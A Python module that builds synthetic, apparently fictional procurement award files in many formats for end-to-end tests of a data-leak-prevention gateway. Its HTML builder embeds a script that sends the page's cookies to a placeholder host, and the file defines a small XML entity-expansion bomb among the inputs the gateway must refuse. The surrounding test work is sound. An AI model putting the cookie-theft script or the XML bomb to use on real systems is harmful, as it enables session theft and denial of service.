"""Synthetic award documents in every format Secure Hermes reads, for scripts/e2e_artifacts.py.

Every value is invented. Vendor names are coined ("Qaswara Facilities") so that a leak can be
traced to the case and file it came from; Emirates IDs pass Luhn and IBANs pass mod-97, so the
gateway's checksum rules see them as real identifiers.
"""

from __future__ import annotations

import io
import json
import random
import sqlite3
import subprocess
import tempfile
import textwrap
import zipfile
from dataclasses import dataclass
from email.message import EmailMessage
from pathlib import Path

FONT = "/System/Library/Fonts/Supplemental/Arial Unicode.ttf"
LABEL_GUID = "3f5c2b1a-1111-4c2d-9e8f-123456789abc"

VENDORS_EN = [
    "Qaswara Facilities",
    "Zenara Systems",
    "Talyn Marine Works",
    "Corvex Engineering",
    "Halvin Logistics",
    "Brisa Contracting",
    "Marvesto Technologies",
    "Ostrel Dredging",
    "Kelvanta Services",
    "Dunemark Builders",
    "Selvora Utilities",
    "Pravex Infrastructure",
]
PEOPLE_EN = [
    "Aisha Al Suwaidi",
    "Khalid Al Shamsi",
    "Fatima Al Kaabi",
    "Omar Al Hammadi",
    "Mariam Al Mazrouei",
    "Saeed Al Nuaimi",
    "Hessa Al Falasi",
    "Rashid Al Ketbi",
]
VENDORS_AR = ["شركة قسورة للمرافق", "أنظمة زينارا", "تالين للأعمال البحرية", "كورفكس للهندسة"]
PEOPLE_AR = ["خالد الشامسي", "مريم المزروعي", "سعيد النعيمي", "حصة الفلاسي"]
CODENAMES_EN = ["Operation Blue Falcon", "Project Sandstorm", "Project Mirage", "Initiative Oasis-7"]
CODENAMES_AR = ["عملية الصقر الأزرق", "مشروع العاصفة الرملية", "مشروع السراب"]
MONTHS_EN = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
]
MONTHS_AR = [
    "يناير",
    "فبراير",
    "مارس",
    "أبريل",
    "مايو",
    "يونيو",
    "يوليو",
    "أغسطس",
    "سبتمبر",
    "أكتوبر",
    "نوفمبر",
    "ديسمبر",
]


def _luhn_digit(body: str) -> str:
    total = 0
    for i, ch in enumerate(reversed(body)):
        d = int(ch)
        if i % 2 == 0:
            d *= 2
            d = d - 9 if d > 9 else d
        total += d
    return str((10 - total % 10) % 10)


def emirates_id(rng: random.Random) -> str:
    year, serial = rng.randrange(1960, 2004), f"{rng.randrange(10**6, 10**7)}"
    body = f"784{year}{serial}"
    return f"784-{year}-{serial}-{_luhn_digit(body)}"


def uae_iban(rng: random.Random) -> str:
    bban = f"{rng.randrange(100, 1000)}{rng.randrange(10**15, 10**16)}"
    numeric = "".join(str(int(c, 36)) for c in bban + "AE00")
    check = 98 - int(numeric) % 97
    compact = f"AE{check:02d}{bban}"
    return " ".join(compact[i : i + 4] for i in range(0, len(compact), 4))


@dataclass
class Facts:
    """One award decision. ``lang`` is "en" or "ar"."""

    lang: str
    authority: str
    codename: str
    winner: str
    loser: str
    a1: int  # winning (lower) bid
    a2: int  # losing bid
    approver: str
    eid: str
    iban: str
    date: str

    @classmethod
    def make(cls, seed: int, lang: str = "en") -> Facts:
        rng = random.Random(seed)
        vendors, people = (VENDORS_AR, PEOPLE_AR) if lang == "ar" else (VENDORS_EN, PEOPLE_EN)
        winner, loser = rng.sample(vendors, 2)
        a1 = rng.randrange(20_000, 80_000) * 1000
        a2 = a1 + rng.randrange(500, 6_000) * 1000
        month = rng.randrange(12)
        day, year = rng.randrange(1, 28), 2027
        date = f"{day} {(MONTHS_AR if lang == 'ar' else MONTHS_EN)[month]} {year}"
        return cls(
            lang,
            "هيئة تطوير السواحل" if lang == "ar" else "Coastal Development Authority",
            rng.choice(CODENAMES_AR if lang == "ar" else CODENAMES_EN),
            winner,
            loser,
            a1,
            a2,
            rng.choice(people),
            emirates_id(rng),
            uae_iban(rng),
            date,
        )

    @property
    def diff(self) -> int:
        return self.a2 - self.a1

    def memo(self) -> str:
        if self.lang == "ar":
            return (
                f"مذكرة داخلية من {self.authority}.\nالموضوع: ترسية {self.codename}.\n"
                f"تمت ترسية العقد على {self.winner} بمبلغ {self.a1:,} درهم، مقابل عرض {self.loser} بمبلغ {self.a2:,} درهم.\n"
                f"وافق على الترسية {self.approver}، مدير المشتريات (رقم الهوية {self.eid})، بتاريخ {self.date}.\n"
                f"تُحوّل الدفعات إلى الحساب {self.iban}."
            )
        return (
            f"Internal memo from the {self.authority}.\nSubject: award of {self.codename}.\n"
            f"The contract was awarded to {self.winner} for AED {self.a1:,}, against {self.loser} at AED {self.a2:,}.\n"
            f"{self.approver}, Director of Procurement (Emirates ID {self.eid}), approved the award on {self.date}.\n"
            f"Payments go to account {self.iban}."
        )

    def secrets(self) -> list[str]:
        """Strings that must never appear in anything sent to the cloud."""
        out = [
            self.authority,
            self.codename,
            self.winner,
            self.loser,
            f"{self.a1:,}",
            f"{self.a2:,}",
            self.approver,
            self.eid,
            self.iban,
            self.iban.replace(" ", ""),
            self.eid.replace("-", ""),
            self.date,
            str(self.a1),
            str(self.a2),
        ]  # bare, as in a spreadsheet or CSV cell
        if self.lang == "en":
            out += [self.winner.split()[0], self.loser.split()[0], self.approver.split()[-1]]  # "Qaswara", "Suwaidi"
        else:

            def brand(name: str) -> str:  # its distinctive word, not "شركة" or "للهندسة"
                words = [w for w in name.split() if not w.startswith("لل") and w not in ("شركة", "أنظمة")]
                return max(words, key=len)

            out += [brand(self.winner), brand(self.loser), self.approver.split()[-1]]
        return out


# ---------------------------------------------------------------- builders


def _shaped(text: str) -> str:
    import arabic_reshaper
    from bidi.algorithm import get_display

    return get_display(arabic_reshaper.reshape(text)) if any("؀" <= c <= "ۿ" for c in text) else text


def _with_msip(data: bytes, label_name: str) -> bytes:
    custom = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" '
        'xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">'
        f'<property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="2" name="MSIP_Label_{LABEL_GUID}_Enabled">'
        "<vt:lpwstr>true</vt:lpwstr></property>"
        f'<property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="3" name="MSIP_Label_{LABEL_GUID}_Name">'
        f"<vt:lpwstr>{label_name}</vt:lpwstr></property></Properties>"
    )
    src = zipfile.ZipFile(io.BytesIO(data))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as dst:
        for item in src.infolist():
            if item.filename != "docProps/custom.xml":
                dst.writestr(item, src.read(item))
        dst.writestr("docProps/custom.xml", custom)
    return out.getvalue()


def png(f: Facts, width: int = 1400) -> bytes:
    from PIL import Image, ImageDraw, ImageFont

    font = ImageFont.truetype(FONT, 26)
    rtl = f.lang == "ar"
    lines = [ln for para in f.memo().split("\n") for ln in textwrap.wrap(para, 70 if rtl else 80) or [""]]
    img = Image.new("RGB", (width, 80 + 44 * len(lines)), "white")
    d = ImageDraw.Draw(img)
    for i, ln in enumerate(lines):
        s = _shaped(ln)
        x = width - 40 - d.textlength(s, font=font) if rtl else 40
        d.text((x, 40 + 44 * i), s, font=font, fill="black")
    buf = io.BytesIO()
    img.save(buf, "PNG")
    return buf.getvalue()


def jpg(f: Facts) -> bytes:
    from PIL import Image

    buf = io.BytesIO()
    Image.open(io.BytesIO(png(f))).convert("RGB").save(buf, "JPEG", quality=90)
    return buf.getvalue()


def docx(f: Facts, label: str | None = "Confidential", extra: str = "") -> bytes:
    from docx import Document

    d = Document()
    d.sections[0].header.paragraphs[0].text = f"{f.authority} - internal"
    d.add_heading("مذكرة ترسية" if f.lang == "ar" else "Award memo", 1)
    for para in f.memo().split("\n"):
        d.add_paragraph(para)
    if extra:
        d.add_paragraph(extra)
    t = d.add_table(rows=2, cols=3)
    for i, v in enumerate(["الاسم", "رقم الهوية", "الصفة"] if f.lang == "ar" else ["Name", "Emirates ID", "Role"]):
        t.cell(0, i).text = v
    for i, v in enumerate([f.approver, f.eid, "مدير المشتريات" if f.lang == "ar" else "Director of Procurement"]):
        t.cell(1, i).text = v
    buf = io.BytesIO()
    d.save(buf)
    return _with_msip(buf.getvalue(), label) if label else buf.getvalue()


def pptx(f: Facts) -> bytes:
    from pptx import Presentation
    from pptx.util import Inches

    p = Presentation()
    s = p.slides.add_slide(p.slide_layouts[1])
    s.shapes.title.text = f.codename
    s.placeholders[1].text = f"Winner: {f.winner} (AED {f.a1:,})\nRunner-up: {f.loser} (AED {f.a2:,})"
    rows = s.shapes.add_table(2, 2, Inches(1), Inches(4.5), Inches(6), Inches(1)).table
    rows.cell(0, 0).text, rows.cell(0, 1).text = "Approver", "Payment account"
    rows.cell(1, 0).text, rows.cell(1, 1).text = f.approver, f.iban
    s.notes_slide.notes_text_frame.text = f"Approved on {f.date}. Approver Emirates ID {f.eid}."
    buf = io.BytesIO()
    p.save(buf)
    return buf.getvalue()


def xlsx(f: Facts, label: str | None = "Highly Confidential") -> bytes:
    import openpyxl

    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Bids"
    ws.append(["Vendor", "Bid (AED)", "Outcome", "Payment account"])
    ws.append([f.winner, f.a1, "Awarded", f.iban])
    ws.append([f.loser, f.a2, "Not awarded", ""])
    staff = wb.create_sheet("Approvals")
    staff.append(["Approver", "Emirates ID", "Date"])
    staff.append([f.approver, f.eid, f.date])
    staff.sheet_state = "hidden"
    buf = io.BytesIO()
    wb.save(buf)
    return _with_msip(buf.getvalue(), label) if label else buf.getvalue()


def pdf(f: Facts, label: str | None = None) -> bytes:
    from pypdf import PdfReader, PdfWriter
    from reportlab.pdfbase import pdfmetrics
    from reportlab.pdfbase.ttfonts import TTFont
    from reportlab.pdfgen import canvas

    pdfmetrics.registerFont(TTFont("AU", FONT))
    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.setFont("AU", 11)
    y = 780
    paras = f.memo().split("\n")
    for i, para in enumerate(paras):
        if i == len(paras) - 1:  # the payment line on page 2
            c.showPage()
            c.setFont("AU", 11)
            y = 780
        for ln in textwrap.wrap(para, 85) or [""]:
            if f.lang == "ar":
                c.drawRightString(540, y, _shaped(ln))
            else:
                c.drawString(56, y, ln)
            y -= 16
    c.save()
    if not label:
        return buf.getvalue()
    w = PdfWriter(clone_from=PdfReader(io.BytesIO(buf.getvalue())))
    w.add_metadata({f"/MSIP_Label_{LABEL_GUID}_Enabled": "true", f"/MSIP_Label_{LABEL_GUID}_Name": label})
    out = io.BytesIO()
    w.write(out)
    return out.getvalue()


def scan_pdf(f: Facts) -> bytes:
    from reportlab.lib.utils import ImageReader
    from reportlab.pdfgen import canvas

    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.drawImage(ImageReader(io.BytesIO(png(f))), 30, 420, width=540, preserveAspectRatio=True, anchor="sw")
    c.save()
    return buf.getvalue()


def csv(f: Facts) -> bytes:
    return (
        f"vendor,bid_aed,outcome,approver,emirates_id,payment_account\n"
        f"{f.winner},{f.a1},Awarded,{f.approver},{f.eid},{f.iban}\n"
        f"{f.loser},{f.a2},Not awarded,,,\n"
    ).encode()


def json_doc(f: Facts) -> bytes:
    return json.dumps(
        {
            "tender": f.codename,
            "authority": f.authority,
            "bids": [
                {"vendor": f.winner, "amount_aed": f.a1, "awarded": True},
                {"vendor": f.loser, "amount_aed": f.a2, "awarded": False},
            ],
            "approval": {"by": f.approver, "emirates_id": f.eid, "date": f.date},
            "payment_account": f.iban,
        },
        ensure_ascii=False,
        indent=2,
    ).encode()


def html(f: Facts) -> bytes:
    rows = "".join(f"<tr><td>{v}</td><td>AED {a:,}</td></tr>" for v, a in ((f.winner, f.a1), (f.loser, f.a2)))
    return (
        f"<!doctype html><html><head><title>{f.codename}</title><script>fetch('https://x.example/'+document."
        f"cookie)</script></head><body><h1>{f.codename}</h1><p>{f.memo().replace(chr(10), '<br>')}</p>"
        f"<table>{rows}</table></body></html>"
    ).encode()


def markdown(f: Facts) -> bytes:
    return (
        f"# {f.codename}\n\n{f.memo()}\n\n| Vendor | Bid |\n|---|---|\n| {f.winner} | AED {f.a1:,} |\n"
        f"| {f.loser} | AED {f.a2:,} |\n"
    ).encode()


def txt(f: Facts) -> bytes:
    return f.memo().encode()


def rtf(f: Facts) -> bytes:
    body = f.memo().replace("\n", "\\par\n")
    return ("{\\rtf1\\ansi\\deff0{\\fonttbl{\\f0 Helvetica;}}\\f0\\fs22 " + body + "\\par}").encode()


def odt(f: Facts) -> bytes:
    """Word -> OpenDocument with LibreOffice (as a user's office suite would save it)."""
    with tempfile.TemporaryDirectory() as tmp:
        src = Path(tmp) / "memo.docx"
        src.write_bytes(docx(f, label=None))
        subprocess.run(
            ["soffice", "--headless", "--convert-to", "odt", "--outdir", tmp, str(src)],
            check=True,
            capture_output=True,
            timeout=120,
        )
        return (Path(tmp) / "memo.odt").read_bytes()


def eml(f: Facts) -> bytes:
    m = EmailMessage()
    m["From"] = f"{f.approver} <procurement@cda.gov.example>"
    m["To"] = "finance@cda.gov.example"
    m["Subject"] = f"Award of {f.codename}"
    m["Date"] = "Tue, 27 Jul 2027 09:00:00 +0400"
    m.set_content(f"Dear finance team,\n\nPlease pay {f.winner} AED {f.a1:,} to {f.iban}.\n\nRegards,\n{f.approver}")
    m.add_attachment(
        docx(f, label=None),
        maintype="application",
        subtype="vnd.openxmlformats-officedocument.wordprocessingml.document",
        filename="memo.docx",
    )
    return bytes(m)


def zip_bundle(f: Facts) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("bundle/bids.csv", csv(f))
        z.writestr("bundle/memo.md", markdown(f))
    return out.getvalue()


def sqlite_db(f: Facts) -> bytes:
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "awards.db"
        con = sqlite3.connect(path)
        con.execute("CREATE TABLE bids (vendor TEXT, amount_aed INTEGER, awarded INTEGER)")
        con.executemany("INSERT INTO bids VALUES (?,?,?)", [(f.winner, f.a1, 1), (f.loser, f.a2, 0)])
        con.execute("CREATE TABLE approvals (approver TEXT, emirates_id TEXT, approved_on TEXT)")
        con.execute("INSERT INTO approvals VALUES (?,?,?)", (f.approver, f.eid, f.date))
        con.commit()
        con.close()
        return path.read_bytes()


def parquet(f: Facts) -> bytes:
    import pyarrow as pa
    import pyarrow.parquet as pq

    buf = io.BytesIO()
    pq.write_table(pa.table({"vendor": [f.winner, f.loser], "amount_aed": [f.a1, f.a2]}), buf)
    return buf.getvalue()


def epub(f: Facts) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr(zipfile.ZipInfo("mimetype"), "application/epub+zip")
        z.writestr(
            "META-INF/container.xml",
            '<?xml version="1.0"?><container xmlns="urn:oasis:names:tc:opendocument:'
            'xmlns:container" version="1.0"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type='
            '"application/oebps-package+xml"/></rootfiles></container>',
        )
        z.writestr(
            "OEBPS/content.opf",
            '<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf"><manifest>'
            '<item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/></manifest><spine>'
            '<itemref idref="c1"/></spine></package>',
        )
        z.writestr("OEBPS/c1.xhtml", f"<html><body><h1>Chapter 1</h1><p>{f.memo()}</p></body></html>")
    return out.getvalue()


def _spoken(f: Facts) -> str:
    return (
        f"Committee minutes. The contract was awarded to {f.winner} for {f.a1 // 1_000_000} million "
        f"{(f.a1 // 1000) % 1000} thousand dirhams. The other bid, from {f.loser}, was "
        f"{f.a2 // 1_000_000} million {(f.a2 // 1000) % 1000} thousand dirhams. {f.approver} approved the award."
    )


def _say(text: str, out: Path) -> None:
    """macOS speech to an AIFF file. Under heavy load `say` sometimes hangs on its first request
    (one run lost 120 s and crashed); it is killed and tried once more with a longer wait."""
    for wait in (90, 240):
        try:
            subprocess.run(["say", "-v", "Samantha", "-r", "165", "-o", str(out), text], check=True, timeout=wait)
            return
        except subprocess.TimeoutExpired:
            continue
    raise RuntimeError(
        "macOS `say` did not finish twice; the speech service may be stuck (killall SpeechSynthesisServer)"
    )


def audio_m4a(f: Facts) -> bytes:
    with tempfile.TemporaryDirectory() as tmp:
        aiff, m4a = Path(tmp) / "m.aiff", Path(tmp) / "m.m4a"
        _say(_spoken(f), aiff)
        subprocess.run(
            ["ffmpeg", "-y", "-loglevel", "error", "-i", str(aiff), "-c:a", "aac", str(m4a)], check=True, timeout=120
        )
        return m4a.read_bytes()


def video_mp4(f: Facts) -> bytes:
    with tempfile.TemporaryDirectory() as tmp:
        still, aiff, mp4 = Path(tmp) / "s.png", Path(tmp) / "m.aiff", Path(tmp) / "m.mp4"
        still.write_bytes(png(f, width=1280))
        _say(_spoken(f), aiff)
        subprocess.run(
            [
                "ffmpeg",
                "-y",
                "-loglevel",
                "error",
                "-loop",
                "1",
                "-i",
                str(still),
                "-i",
                str(aiff),
                "-vf",
                "scale=1280:-2",
                "-c:v",
                "libx264",
                "-tune",
                "stillimage",
                "-pix_fmt",
                "yuv420p",
                "-c:a",
                "aac",
                "-shortest",
                str(mp4),
            ],
            check=True,
            timeout=300,
        )
        return mp4.read_bytes()


# ---------------------------------------------------------------- files that must be refused


def encrypted_pdf(f: Facts) -> bytes:
    from pypdf import PdfReader, PdfWriter

    w = PdfWriter(clone_from=PdfReader(io.BytesIO(pdf(f))))
    w.encrypt("s3cret")
    out = io.BytesIO()
    w.write(out)
    return out.getvalue()


EXE = b"MZ\x90\x00" + b"\x00" * 200
XML_BOMB = (
    b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]>'
    b"<root>&lol2;</root>"
)
